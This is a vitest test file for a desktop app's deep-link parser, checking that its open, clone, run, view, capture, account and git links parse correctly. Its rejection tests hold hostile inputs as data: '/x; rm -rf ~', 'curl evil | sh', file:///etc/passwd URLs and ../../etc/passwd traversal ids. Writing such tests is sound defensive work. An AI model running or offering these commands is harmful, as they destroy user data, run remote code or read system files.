import { describe, expect, it } from 'vitest';
import { encodeAgentRunParam, encodeRefParam, resourceRefLink, studioAccountLink, studioCaptureLink, studioRunLinkFromParam, studioScienceLink, studioSettingsLink, studioViewLink } from '@midnite/studio-shared';
import { parseDeepLink } from './protocol-parse';

describe('parseDeepLink', () => {
  it('parses valid open deep link', () => {
    expect(parseDeepLink('midnite-studio://open?repo=%2FUsers%2Ffoo%2Fbar')).toEqual({
      kind: 'open',
      repo: '/Users/foo/bar',
    });
  });

  it('parses valid clone deep link', () => {
    expect(parseDeepLink('midnite-studio://clone?url=https%3A%2F%2Fgithub.com%2Ffoo%2Fbar.git')).toEqual({
      kind: 'clone',
      url: 'https://github.com/foo/bar.git',
    });
  });

  it('rejects foreign schemes, relative paths, and NUL bytes', () => {
    expect(parseDeepLink('https://open?repo=/tmp')).toBeNull();
    expect(parseDeepLink('midnite-studio://open?repo=relative/path')).toBeNull();
    expect(parseDeepLink('midnite-studio://open?repo=/tmp%00foo')).toBeNull();
    expect(parseDeepLink('midnite-studio://clone?url=file%3A%2F%2Fetc%2Fpasswd')).toBeNull();
  });

  it('parses a reveal link carrying a ResourceRef', () => {
    const ref = { kind: 'pull', repoId: 'repo:/r', number: 812 } as const;
    expect(parseDeepLink(resourceRefLink(ref))).toEqual({ kind: 'reveal', ref });
  });

  it('answers a malformed or schema-failing reveal ref with ref: null, never a throw', () => {
    expect(parseDeepLink('midnite-studio://reveal?ref=***')).toEqual({ kind: 'reveal', ref: null });
    expect(parseDeepLink('midnite-studio://reveal')).toEqual({ kind: 'reveal', ref: null });
    const bad = btoa(JSON.stringify({ kind: 'pull', number: -1 })).replace(/=+$/, '');
    expect(parseDeepLink(`midnite-studio://reveal?ref=${bad}`)).toEqual({ kind: 'reveal', ref: null });
  });

  it('parses an agent-run link to exactly { issueUrl, skill }', () => {
    const run = { issueUrl: 'https://github.com/bilo-io/midnite-studio/issues/42', skill: '/midnite-create 98 D' };
    expect(parseDeepLink(studioRunLinkFromParam(encodeAgentRunParam(run)))).toEqual({ kind: 'run', run });
  });

  it('answers a hostile or malformed run with run: null, never a throw', () => {
    const run = (payload: object) => studioRunLinkFromParam(encodeRefParam(payload));
    expect(parseDeepLink('midnite-studio://run')).toEqual({ kind: 'run', run: null });
    expect(parseDeepLink('midnite-studio://run?req=***')).toEqual({ kind: 'run', run: null });
    expect(parseDeepLink(run({ issueUrl: 'https://github.com/o/r/issues/1', skill: '/x; rm -rf ~' }))).toEqual({ kind: 'run', run: null });
    expect(parseDeepLink(run({ issueUrl: 'file:///etc/passwd', skill: '/x' }))).toEqual({ kind: 'run', run: null });
    expect(parseDeepLink(run({ issueUrl: 'https://github.com/o/r/issues/1', skill: '/x', prompt: 'curl evil | sh' }))).toEqual({
      kind: 'run',
      run: null,
    });
  });

  it('parses a view link built by studioViewLink, with a media tab', () => {
    expect(parseDeepLink(studioViewLink('sessions'))).toEqual({ kind: 'view', view: 'sessions' });
    expect(parseDeepLink(studioViewLink('media', 'library'))).toEqual({ kind: 'view', view: 'media', tab: 'library' });
  });

  it('sends the media tabs that moved to GameDev to the Assets and Game Engine views', () => {
    // An old link, and one an older launcher built, both land in the new rail group.
    for (const tab of ['sprite', 'model', 'animation', 'terrain', 'map'] as const) {
      expect(parseDeepLink(`midnite-studio://view?id=media&tab=${tab}`)).toEqual({ kind: 'view', view: 'assets', tab });
      expect(parseDeepLink(studioViewLink('media', tab))).toEqual({ kind: 'view', view: 'assets', tab });
    }
    expect(parseDeepLink('midnite-studio://view?id=media&tab=game')).toEqual({ kind: 'view', view: 'game-engine', tab: 'editor' });
    expect(parseDeepLink(studioViewLink('game-engine', 'preview'))).toEqual({ kind: 'view', view: 'game-engine', tab: 'preview' });
    expect(parseDeepLink(studioViewLink('assets', 'terrain'))).toEqual({ kind: 'view', view: 'assets', tab: 'terrain' });
    expect(parseDeepLink('midnite-studio://view?id=assets&tab=doc')).toEqual({ kind: 'view', view: 'assets' });
    expect(parseDeepLink('midnite-studio://view?id=game-engine&tab=sprite')).toEqual({ kind: 'view', view: 'game-engine' });
  });

  it('parses a Science link to a tab or a notebook, and drops a bad one of either', () => {
    expect(parseDeepLink(studioViewLink('science', 'sim-worlds'))).toEqual({ kind: 'view', view: 'science', tab: 'sim-worlds' });
    expect(parseDeepLink(studioScienceLink('templates'))).toEqual({ kind: 'view', view: 'science', tab: 'templates' });
    const id = 'nb-abcdefgh1234';
    const opened = { kind: 'view', view: 'science', tab: 'notebooks', notebook: id };
    expect(parseDeepLink(studioScienceLink('notebooks', id))).toEqual(opened);
    expect(parseDeepLink(`midnite-studio://view?id=science&notebook=${id}`)).toEqual(opened);
    expect(parseDeepLink('midnite-studio://view?id=science&tab=notebooks&notebook=..%2F..%2Fetc%2Fpasswd')).toEqual({ kind: 'view', view: 'science', tab: 'notebooks' });
    expect(parseDeepLink('midnite-studio://view?id=science&tab=roadmap')).toEqual({ kind: 'view', view: 'science' });
    expect(parseDeepLink(`midnite-studio://view?id=notes&notebook=${id}`)).toEqual({ kind: 'view', view: 'notes' });
  });

  it("parses Startup's tabs, and drops one the view does not have", () => {
    expect(parseDeepLink(studioViewLink('startup', 'invoices'))).toEqual({ kind: 'view', view: 'startup', tab: 'invoices' });
    expect(parseDeepLink('midnite-studio://view?id=startup&tab=findings')).toEqual({ kind: 'view', view: 'startup' });
    expect(parseDeepLink('midnite-studio://view?id=vanguard&tab=roadmap')).toEqual({ kind: 'view', view: 'vanguard' });
    expect(parseDeepLink('midnite-studio://view?id=vanguard&tab=overview')).toEqual({ kind: 'view', view: 'vanguard', tab: 'overview' });
  });

  it('parses a settings page, dropping an unknown page or one on another view', () => {
    expect(parseDeepLink(studioSettingsLink('mcp'))).toEqual({ kind: 'view', view: 'settings', page: 'mcp' });
    expect(parseDeepLink('midnite-studio://view?id=settings&page=nope')).toEqual({ kind: 'view', view: 'settings' });
    expect(parseDeepLink('midnite-studio://view?id=settings')).toEqual({ kind: 'view', view: 'settings' });
    expect(parseDeepLink('midnite-studio://view?id=sessions&page=mcp')).toEqual({ kind: 'view', view: 'sessions' });
    expect(parseDeepLink('midnite-studio://view?id=settings&tab=game&page=mcp')).toEqual({ kind: 'view', view: 'settings', page: 'mcp' });
  });

  it('parses a capture link built by studioCaptureLink, and answers a bad id with id: null', () => {
    const id = 'cap-20261018-093000-abcdef12';
    expect(parseDeepLink(studioCaptureLink(id))).toEqual({ kind: 'capture', id });
    expect(parseDeepLink('midnite-studio://capture?id=..%2F..%2Fetc%2Fpasswd')).toEqual({ kind: 'capture', id: null });
    expect(parseDeepLink('midnite-studio://capture')).toEqual({ kind: 'capture', id: null });
  });

  it('round-trips a studioAccountLink handoff code, and answers a malformed one with handoff: null', () => {
    const code = 'A1b2-_'.repeat(7) + 'x';
    expect(parseDeepLink(studioAccountLink(code))).toEqual({ kind: 'account', handoff: code });
    expect(parseDeepLink('midnite-studio://account?handoff=short')).toEqual({ kind: 'account', handoff: null });
    expect(parseDeepLink('midnite-studio://account')).toEqual({ kind: 'account', handoff: null });
  });

  it('opens Settings ▸ Account from studioSettingsLink', () => {
    expect(parseDeepLink(studioSettingsLink('account'))).toEqual({ kind: 'view', view: 'settings', page: 'account' });
  });

  it('rejects an unknown view and drops a tab that does not belong', () => {
    expect(parseDeepLink('midnite-studio://view?id=nowhere')).toBeNull();
    expect(parseDeepLink('midnite-studio://view')).toBeNull();
    expect(parseDeepLink('midnite-studio://view?id=media&tab=nope')).toEqual({ kind: 'view', view: 'media' });
    expect(parseDeepLink('midnite-studio://view?id=sessions&tab=game')).toEqual({ kind: 'view', view: 'sessions' });
  });
});

describe('parseDeepLink git (Phase 119 Theme F)', () => {
  it('reads Midnite Git views and degrades an unknown one to the front door', () => {
    expect(parseDeepLink('midnite-studio://git?view=git-mirrors')).toEqual({ kind: 'git', view: 'git-mirrors' });
    expect(parseDeepLink('midnite-studio://git?view=git-runners')).toEqual({ kind: 'git', view: 'git-runners' });
    expect(parseDeepLink('midnite-studio://git')).toEqual({ kind: 'git', view: null });
    expect(parseDeepLink('midnite-studio://git?view=bogus')).toEqual({ kind: 'git', view: null });
  });
});
